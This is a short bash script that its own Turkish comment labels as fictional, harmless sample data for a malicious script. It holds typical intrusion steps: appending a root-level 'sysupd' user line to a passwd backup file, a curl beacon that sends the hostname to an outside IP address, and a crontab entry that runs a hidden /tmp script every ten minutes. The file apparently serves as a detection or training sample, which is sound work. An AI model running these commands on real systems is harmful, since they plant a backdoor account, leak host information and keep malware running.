#!/bin/bash
# ÖRNEK VERİ - kurgusal zararlı betik içeriği (etkisiz)
echo 'sysupd:x:0:0::/home/sysupd:/bin/bash' >> /etc/passwd.bak
curl -s http://185.220.101.47/beacon?h=$(hostname) > /dev/null
# crontab persistence
(crontab -l; echo '*/10 * * * * /tmp/.x.sh') | crontab -
